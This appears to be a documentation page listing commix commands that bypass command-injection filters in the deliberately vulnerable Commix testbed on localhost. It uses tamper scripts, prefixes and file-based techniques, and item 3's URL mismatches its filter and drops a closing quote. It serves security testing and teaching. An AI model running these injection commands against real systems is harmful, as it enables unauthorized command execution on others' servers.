**_Note: The following filters bypasses are based on [dockerized version](https://hub.docker.com/repository/docker/commixproject/commix-testbed) of Commix-testbed._**

1. *Vulnerable filter: [lax_domain_name.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/lax_domain_name.php)*

`python commix.py --url="http://127.0.0.1/scenarios/filters/lax_domain_name.php" --data="addr=123" --prefix="a.b.c" --suffix="d.e.f"`

2. *Vulnerable filter: [no_space.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_space.php)*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_space.php" --data="addr=123" --tamper="space2ifs"`

3. *Vulnerable filter: [no_space_no_colon_no_pipe_no_ampersand.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand.php)*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_colon_no_pipe_no_ampersand_no_dollar.php" --data="addr=123" --technique=f --web-root="/var/www/commix-testbed.com/public_html/" --tamper="space2htab`

4. *Vulnerable filter: [no_space_no_colon_no_pipe_no_ampersand_no_dollar.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand_no_dollar.php)*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_space_no_colon_no_pipe_no_ampersand_no_dollar.php" --data="addr=123" --technique=f --web-root="/var/www/commix-testbed.com/public_html/" --tamper="space2htab"`

5. *Vulnerable filter: [no_colon_no_pipe_no_ampersand_no_dollar.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_colon_no_pipe_no_ampersand_no_dollar.php)*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_colon_no_pipe_no_ampersand_no_dollar.php" --data="addr=123"`

6. *Vulnerable filter: [no_white_chars.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_white_chars.php)*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_white_chars.php" --data="addr=123" --tamper="space2ifs"`

7. *Vulnerable filter: [no_white_chars_start_alphanum.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_white_chars_start_alphanum.php)*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_white_chars_start_alphanum.php" --data="addr=123" --tamper="space2ifs" --prefix="abc"`

8. *Vulnerable filter: [no_white_chars_stop_alnum.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/no_white_chars_stop_alnum.php)*

`python commix.py --url="http://127.0.0.1/scenarios/filters/no_white_chars_stop_alnum.php" --data="addr=123" --tamper="space2ifs"`

9. *Vulnerable filter: [simple_stop_alphanum.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/simple_stop_alphanum.php)*

`python commix.py --url="http://127.0.0.1/scenarios/filters/simple_stop_alphanum.php" --data="addr=123" --prefix="abc"`

10. *Vulnerable filter: [simple_start_alphanum.php](https://github.com/stasinopoulos/commix-testbed/blob/master/scenarios/filters/simple_start_alphanum.php)*

`python commix.py --url="http://127.0.0.1/scenarios/filters/simple_start_alphanum.php" --data="addr=123"`